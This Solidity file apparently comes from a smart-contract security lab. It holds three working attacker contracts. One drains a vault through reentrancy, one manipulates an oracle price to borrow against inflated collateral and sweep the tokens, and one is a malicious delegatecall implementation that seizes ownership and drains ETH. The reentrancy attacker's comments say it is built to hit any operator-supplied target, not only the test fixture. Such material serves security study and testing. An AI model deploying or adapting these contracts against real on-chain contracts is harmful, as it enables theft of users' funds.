// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {VulnerableVault} from "./VulnerableVault.sol";
import {OraclePool} from "./OraclePool.sol";
import {VulnerableLending} from "./VulnerableLending.sol";
import {SimpleToken} from "./SimpleToken.sol";
import {DelegatingVault} from "./DelegatingVault.sol";

/// @title ReentrancyAttacker
/// @notice Re-enters `VulnerableVault.withdrawAll()` from the ETH `receive()`
///         hook until the vault's accounting is drained. Triggerable from a plain
///         local node with an impersonated account: just call `attack{value:...}()`.
/// @notice Minimal vault interface, so the attacker works against any contract
///         exposing this surface — the built-in fixture OR an operator-supplied
///         target bound at the in-scope address.
interface IVault {
    function deposit() external payable;
    function withdraw(uint256 sharesAmount) external;
    function withdrawAll() external;
    function shares(address) external view returns (uint256);
    function vaultBalance() external view returns (uint256);
}

contract ReentrancyAttacker {
    // Typed as a plain address with IVault call sites, not a concrete fixture:
    // the same attacker contract works against a bound target as well.
    address public immutable vault;
    address public immutable owner;

    uint256 public attackCount;
    bool private _attacking;
    uint256 private _remaining;

    event AttackStarted(uint256 startBalance);
    event Reentry(uint256 count, uint256 vaultBalance);
    event Collected(uint256 amount);

    error NotOwner();
    error AlreadyAttacking();
    error NothingToCollect();
    error ZeroAmount();

    constructor(address vault_) {
        vault = vault_;
        owner = msg.sender;
    }

    /// @notice Deposit into the vault and then drain it via re-entrancy.
    function attack(uint256 recursions) external payable {
        if (msg.sender != owner) revert NotOwner();
        if (_attacking) revert AlreadyAttacking();
        if (recursions == 0) {
            recursions = 1;
        }

        // Seed the vault with the funded deposit so the re-entrant withdrawals have
        // something to multiply: the first `withdraw(held)` pays `held`, and each
        // re-entrant frame pays the same stale `held` again — the vault pays
        // out across the recursion budget.
        if (msg.value == 0) {
            revert ZeroAmount();
        }
        IVault(vault).deposit{value: msg.value}();

        _attacking = true;
        _remaining = recursions;
        emit AttackStarted(address(this).balance);
        IVault(vault).withdrawAll();
        _attacking = false;
        _remaining = 0;
    }

    /// @notice Re-entry point: every ETH payout from the vault lands here and
    ///         re-enters the withdrawal while recursion budget remains.
    receive() external payable {
        if (!_attacking || _remaining == 0) return;

        uint256 held = IVault(vault).shares(address(this));
        if (held == 0) return;
        uint256 vaultBalance = IVault(vault).vaultBalance();
        if (held > vaultBalance) held = vaultBalance;
        if (held == 0) return;

        _remaining -= 1;
        attackCount += 1;
        emit Reentry(attackCount, vaultBalance);
        IVault(vault).withdraw(held);
    }

    /// @notice Sweep everything the attacker holds to the owner.
    function collect() external {
        if (msg.sender != owner) revert NotOwner();
        uint256 balance = address(this).balance;
        if (balance == 0) revert NothingToCollect();
        (bool ok, ) = owner.call{value: balance}("");
        require(ok, "collect failed");
        emit Collected(balance);
    }

    /// @notice ETH this attacker currently holds.
    function attackerBalance() external view returns (uint256) {
        return address(this).balance;
    }
}

/// @title OracleAttacker
/// @notice Manipulates the OraclePool spot price with a `swap`, then borrows
///         against thin collateral and sweeps the borrowed tokens out.
contract OracleAttacker {
    OraclePool public immutable pool;
    VulnerableLending public immutable lending;
    SimpleToken public immutable collateralToken;
    SimpleToken public borrowedToken;
    address public immutable owner;

    uint256 public borrowed;

    event PriceManipulated(uint256 newPrice);
    event BorrowedAndSwept(uint256 borrowedTotal, uint256 sweptAmount);

    error NotOwner();
    error NothingToSweep();
    error ZeroAmount();

    constructor(OraclePool pool_, VulnerableLending lending_, SimpleToken collateralToken_) {
        pool = pool_;
        lending = lending_;
        collateralToken = collateralToken_;
        owner = msg.sender;
    }

    /// @notice Set the borrowed token once it is known (all constructor args stay
    ///         plain addresses, no mainnet addresses required).
    function setBorrowedToken(SimpleToken token) external {
        require(msg.sender == owner, "owner");
        borrowedToken = token;
    }

    /// @notice 1) swap pool reserves to move the spot price, 2) post thin
    ///         collateral, 3) borrow more than the collateral is worth, 4) sweep.
    function attack(uint256 swapAmount, uint256 collateralAmount, uint256 borrowAmount)
        external payable
    {
        if (msg.sender != owner) revert NotOwner();

        // Push the spot price UP by adding ETH to the pool's ETH reserve. With
        // price = ethReserve / tokenReserve, an ETH-side swap inflates the
        // reported price of the collateral, so thin collateral appears valuable.
        if (msg.value > 0) {
            // Move the spot price sharply: the ETH-side swap inflates
            // ethReserve, and price = ethReserve / tokenReserve.
            pool.swap{value: msg.value}(address(borrowedToken), 0);
            emit PriceManipulated(pool.getPrice(address(borrowedToken)));
        } else if (swapAmount > 0) {
            pool.swap(address(borrowedToken), swapAmount);
            emit PriceManipulated(pool.getPrice(address(borrowedToken)));
        }

        if (collateralAmount > 0) {
            collateralToken.approve(address(lending), collateralAmount);
            lending.addCollateral(collateralAmount);
        }

        if (borrowAmount > 0) {
            lending.borrow(address(borrowedToken), borrowAmount);
            borrowed += borrowAmount;
        }

        _sweep();
        emit BorrowedAndSwept(borrowed, borrowedToken.balanceOf(address(this)));
    }

    /// @notice Transfer every borrowed token held by this contract to the owner.
    function drain() external {
        if (msg.sender != owner) revert NotOwner();
        _sweep();
    }

    function _sweep() private {
        uint256 balance = borrowedToken.balanceOf(address(this));
        if (balance == 0) revert NothingToSweep();
        borrowedToken.transfer(owner, balance);
    }
}

/// @title DelegatecallAttacker
/// @notice Malicious implementation used against `DelegatingVault`. Because the
///         vault `delegatecall`s this code, the functions below run with the
///         vault's storage: `owner` (slot 0), `implementation` (slot 1),
///         `totalDeposits` (slot 2) and `shares` (slot 3).
contract DelegatecallAttacker {
    /// @dev Keep the vault's storage layout visible for readability.
    address public owner;
    address public implementation;
    uint256 public totalDeposits;
    mapping(address => uint256) public shares;

    event OwnerClaimed(address indexed newOwner);
    event FundsDrained(address indexed to, uint256 amount);

    /// @notice Take over the vault: writes `owner = msg.sender` into the vault's
    ///         storage slot 0 of the delegating context.
    function claimOwnership() external {
        owner = msg.sender;
        emit OwnerClaimed(msg.sender);
    }

    /// @notice Mint shares to `to` in the vault's storage (slot 3); the shares
    ///         can then be withdrawn through `DelegatingVault.withdraw`.
    function mintShares(address to, uint256 amount) external {
        shares[to] += amount;
    }

    /// @notice Send the vault's entire ETH balance to `to`.
    function drainFunds(address payable to) external {
        uint256 amount = address(this).balance;
        if (amount > 0) {
            (bool ok, ) = to.call{value: amount}("");
            require(ok, "drain failed");
        }
        emit FundsDrained(to, amount);
    }

    /// @notice Convenience entrypoint: claim ownership and drain in one call.
    function claimAndDrain(address payable to) external {
        owner = msg.sender;
        uint256 amount = address(this).balance;
        if (amount > 0) {
            (bool ok, ) = to.call{value: amount}("");
            require(ok, "drain failed");
        }
        emit OwnerClaimed(msg.sender);
        emit FundsDrained(to, amount);
    }
}
